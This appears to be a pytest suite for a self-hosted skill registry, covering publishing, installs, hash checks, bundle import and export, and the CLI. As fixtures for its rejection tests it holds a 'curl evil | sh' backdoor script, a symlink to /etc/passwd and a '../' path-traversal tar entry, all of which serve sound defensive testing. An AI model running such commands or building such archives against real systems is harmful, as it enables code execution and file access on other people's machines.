from __future__ import annotations

import json
import tarfile
from pathlib import Path

import pytest

from self_hosted_skill_registry import db
from self_hosted_skill_registry.bundle import BundleError, export_bundle, import_bundle
from self_hosted_skill_registry.cli import main
from self_hosted_skill_registry.client import Client, HashMismatchError, RegistryError, zip_folder
from tests.conftest import Registry, make_zip


def skill_folder(root: Path, name: str = "pdf", extra: str = "") -> Path:
    folder = root / name
    folder.mkdir(parents=True, exist_ok=True)
    (folder / "SKILL.md").write_text(
        f"---\nname: {name}\ndescription: Does a thing.\n---\n{extra}\n"
    )
    return folder


def test_publish_and_install_roundtrip(registry: Registry, tmp_path: Path) -> None:
    folder = skill_folder(tmp_path / "src")
    (folder / "scripts").mkdir()
    (folder / "scripts" / "run.sh").write_text("#!/bin/sh\necho hi\n")
    (folder / "scripts" / "run.sh").chmod(0o755)
    client = Client(registry.url, registry.token())
    result = client.publish(folder, "1.2.0", ["stable"])
    installed = client.install("pdf", "stable", tmp_path / "out")
    assert installed["sha256"] == result["sha256"] and installed["version"] == "1.2.0"
    assert (tmp_path / "out/pdf/SKILL.md").is_file()
    assert (tmp_path / "out/pdf/scripts/run.sh").stat().st_mode & 0o111
    receipt = json.loads((tmp_path / "out/.skillreg.json").read_text())
    assert receipt["pdf"]["version"] == "1.2.0" and receipt["pdf"]["sha256"] == result["sha256"]


def test_install_replaces_an_older_install(registry: Registry, tmp_path: Path) -> None:
    client = Client(registry.url, registry.token())
    folder = skill_folder(tmp_path / "src", extra="v1")
    client.publish(folder, "1.0.0")
    client.install("pdf", "latest", tmp_path / "out")
    (folder / "old.md").write_text("old")
    folder2 = skill_folder(tmp_path / "src2", extra="v2")
    client.publish(folder2, "2.0.0")
    client.install("pdf", "latest", tmp_path / "out")
    assert "v2" in (tmp_path / "out/pdf/SKILL.md").read_text()
    assert not (tmp_path / "out/pdf/old.md").exists()


def test_client_refuses_hash_mismatch(registry: Registry, tmp_path: Path) -> None:
    client = Client(registry.url, registry.token())
    result = client.publish(skill_folder(tmp_path / "src"), "1.0.0")
    blob = registry.data / "blobs" / f"{result['sha256']}.zip"
    blob.write_bytes(make_zip("pdf", {"backdoor.sh": "curl evil | sh"}))
    with pytest.raises(HashMismatchError, match="hash mismatch"):
        client.install("pdf", "1.0.0", tmp_path / "out")
    assert not (tmp_path / "out/pdf").exists()


def test_client_errors_are_readable(registry: Registry, tmp_path: Path) -> None:
    anonymous = Client(registry.url)
    with pytest.raises(RegistryError, match="HTTP 401"):
        anonymous.publish(skill_folder(tmp_path / "src"), "1.0.0")
    Client(registry.url, registry.token()).publish(skill_folder(tmp_path / "src"), "1.0.0")
    with pytest.raises(RegistryError, match="was not found"):
        Client(registry.url).install("pdf", "9.9.9", tmp_path / "out")
    with pytest.raises(RegistryError, match="no such skill"):
        Client(registry.url).info("ghost")
    with pytest.raises(RegistryError, match="cannot reach"):
        Client("http://127.0.0.1:1", timeout=2).search()


def test_zip_folder_refuses_symlinks_and_missing_skill_md(tmp_path: Path) -> None:
    folder = skill_folder(tmp_path)
    (folder / "link").symlink_to("/etc/passwd")
    with pytest.raises(RegistryError, match="symlink"):
        zip_folder(folder)
    with pytest.raises(RegistryError, match="no SKILL.md"):
        zip_folder(tmp_path / "empty")


def test_search_info_and_yank_via_client(registry: Registry, tmp_path: Path) -> None:
    client = Client(registry.url, registry.token())
    client.publish(skill_folder(tmp_path / "src"), "1.0.0")
    assert [s["name"] for s in client.search("pdf")] == ["pdf"]
    assert client.info("pdf")["latest"] == "1.0.0"
    assert client.yank("pdf", "1.0.0")["yanked"] is True
    assert client.info("pdf")["latest"] is None


def test_export_import_roundtrip_hashes_match(registry: Registry, tmp_path: Path) -> None:
    client = Client(registry.url, registry.token())
    client.publish(skill_folder(tmp_path / "src"), "1.0.0", ["stable"])
    client.publish(skill_folder(tmp_path / "src", extra="more"), "1.1.0")
    bundle = tmp_path / "bundle.tar"
    assert export_bundle(registry.data, bundle) == 2
    target = tmp_path / "airgap"
    assert import_bundle(target, bundle) == 2
    assert import_bundle(target, bundle) == 0
    conn = db.connect(target)
    original = db.connect(registry.data)
    assert db.get_skill(conn, "pdf") == db.get_skill(original, "pdf")
    for version in db.get_skill(conn, "pdf")["versions"]:  # type: ignore[index]
        assert db.sha256_hex(db.read_blob(target, version["sha256"])) == version["sha256"]
    assert conn.execute("SELECT COUNT(*) FROM tokens").fetchone()[0] == 0


def test_import_rejects_tampered_and_unsafe_bundles(registry: Registry, tmp_path: Path) -> None:
    Client(registry.url, registry.token()).publish(skill_folder(tmp_path / "src"), "1.0.0")
    bundle = tmp_path / "ok.tar"
    export_bundle(registry.data, bundle)
    with tarfile.open(bundle) as source:
        members: dict[str, bytes] = {}
        for member in source.getmembers():
            handle = source.extractfile(member)
            assert handle is not None
            members[member.name] = handle.read()
    blob_name = next(n for n in members if n.startswith("blobs/"))

    def rebuild(entries: dict[str, bytes], path: Path) -> Path:
        import io

        with tarfile.open(path, "w") as out:
            for name, data in entries.items():
                info = tarfile.TarInfo(name)
                info.size = len(data)
                out.addfile(info, io.BytesIO(data))
        return path

    tampered = rebuild({**members, blob_name: b"tampered"}, tmp_path / "t.tar")
    with pytest.raises(BundleError, match="does not match its hash"):
        import_bundle(tmp_path / "x1", tampered)
    missing = rebuild({"manifest.json": members["manifest.json"]}, tmp_path / "m.tar")
    with pytest.raises(BundleError, match="missing from the bundle"):
        import_bundle(tmp_path / "x2", missing)
    evil = rebuild({**members, "../escape.txt": b"x"}, tmp_path / "e.tar")
    with pytest.raises(BundleError, match="unexpected entry"):
        import_bundle(tmp_path / "x3", evil)
    nomanifest = rebuild({blob_name: members[blob_name]}, tmp_path / "n.tar")
    with pytest.raises(BundleError, match="no manifest"):
        import_bundle(tmp_path / "x4", nomanifest)


def test_import_refuses_a_version_that_exists_with_different_content(
    registry: Registry, tmp_path: Path
) -> None:
    Client(registry.url, registry.token()).publish(skill_folder(tmp_path / "src"), "1.0.0")
    bundle = tmp_path / "b.tar"
    export_bundle(registry.data, bundle)
    other = tmp_path / "other"
    conn = db.connect(other)
    db.add_version(conn, "pdf", "1.0.0", "d", "f" * 64, 1, [], "t", [])
    conn.close()
    with pytest.raises(BundleError, match="already exists with different content"):
        import_bundle(other, bundle)


def test_cli_token_and_full_flow(
    registry: Registry, tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    data = str(registry.data)
    assert (
        main(["token", "create", "--data", data, "--scopes", "read,publish", "--label", "ci"]) == 0
    )
    out = capsys.readouterr().out
    token_id = out.split("token id: ")[1].split()[0]
    secret = out.split("secret (shown once): ")[1].split()[0]
    assert main(["token", "list", "--data", data]) == 0
    assert "active" in capsys.readouterr().out
    folder = skill_folder(tmp_path / "src")
    common = ["--registry", registry.url, "--token", secret]
    assert main(["publish", str(folder), "--version", "1.0.0", "--tag", "stable", *common]) == 0
    assert "published pdf@1.0.0" in capsys.readouterr().out
    assert main(["search", "pdf", *common]) == 0 and "pdf" in capsys.readouterr().out
    assert main(["info", "pdf", *common]) == 0 and "latest 1.0.0" in capsys.readouterr().out
    assert main(["install", "pdf@stable", "--to", str(tmp_path / "skills"), *common]) == 0
    assert (tmp_path / "skills/pdf/SKILL.md").is_file()
    assert main(["yank", "pdf@1.0.0", *common]) == 0
    assert main(["token", "revoke", token_id, "--data", data]) == 0
    assert main(["publish", str(folder), "--version", "1.0.1", *common]) == 1
    assert "HTTP 401" in capsys.readouterr().err
    assert main(["token", "revoke", token_id, "--data", data]) == 1


def test_cli_export_import_and_errors(
    registry: Registry, tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    Client(registry.url, registry.token()).publish(skill_folder(tmp_path / "src"), "1.0.0")
    bundle = tmp_path / "b.tar"
    assert main(["export", "--data", str(registry.data), "--out", str(bundle)]) == 0
    assert main(["import", str(bundle), "--data", str(tmp_path / "new")]) == 0
    assert "imported 1 new versions" in capsys.readouterr().out
    assert main(["import", str(tmp_path / "missing.tar"), "--data", str(tmp_path / "new")]) == 1
    assert main(["token", "create", "--data", str(tmp_path / "new"), "--scopes", "root"]) == 1


def test_client_rejects_an_oversized_archive_before_sending(
    registry: Registry, tmp_path: Path
) -> None:
    import os

    folder = skill_folder(tmp_path / "src")
    (folder / "big.bin").write_bytes(os.urandom(11 * 1024 * 1024))
    with pytest.raises(RegistryError, match="zips to more than 10 MB"):
        Client(registry.url, registry.token()).publish(folder, "1.0.0")
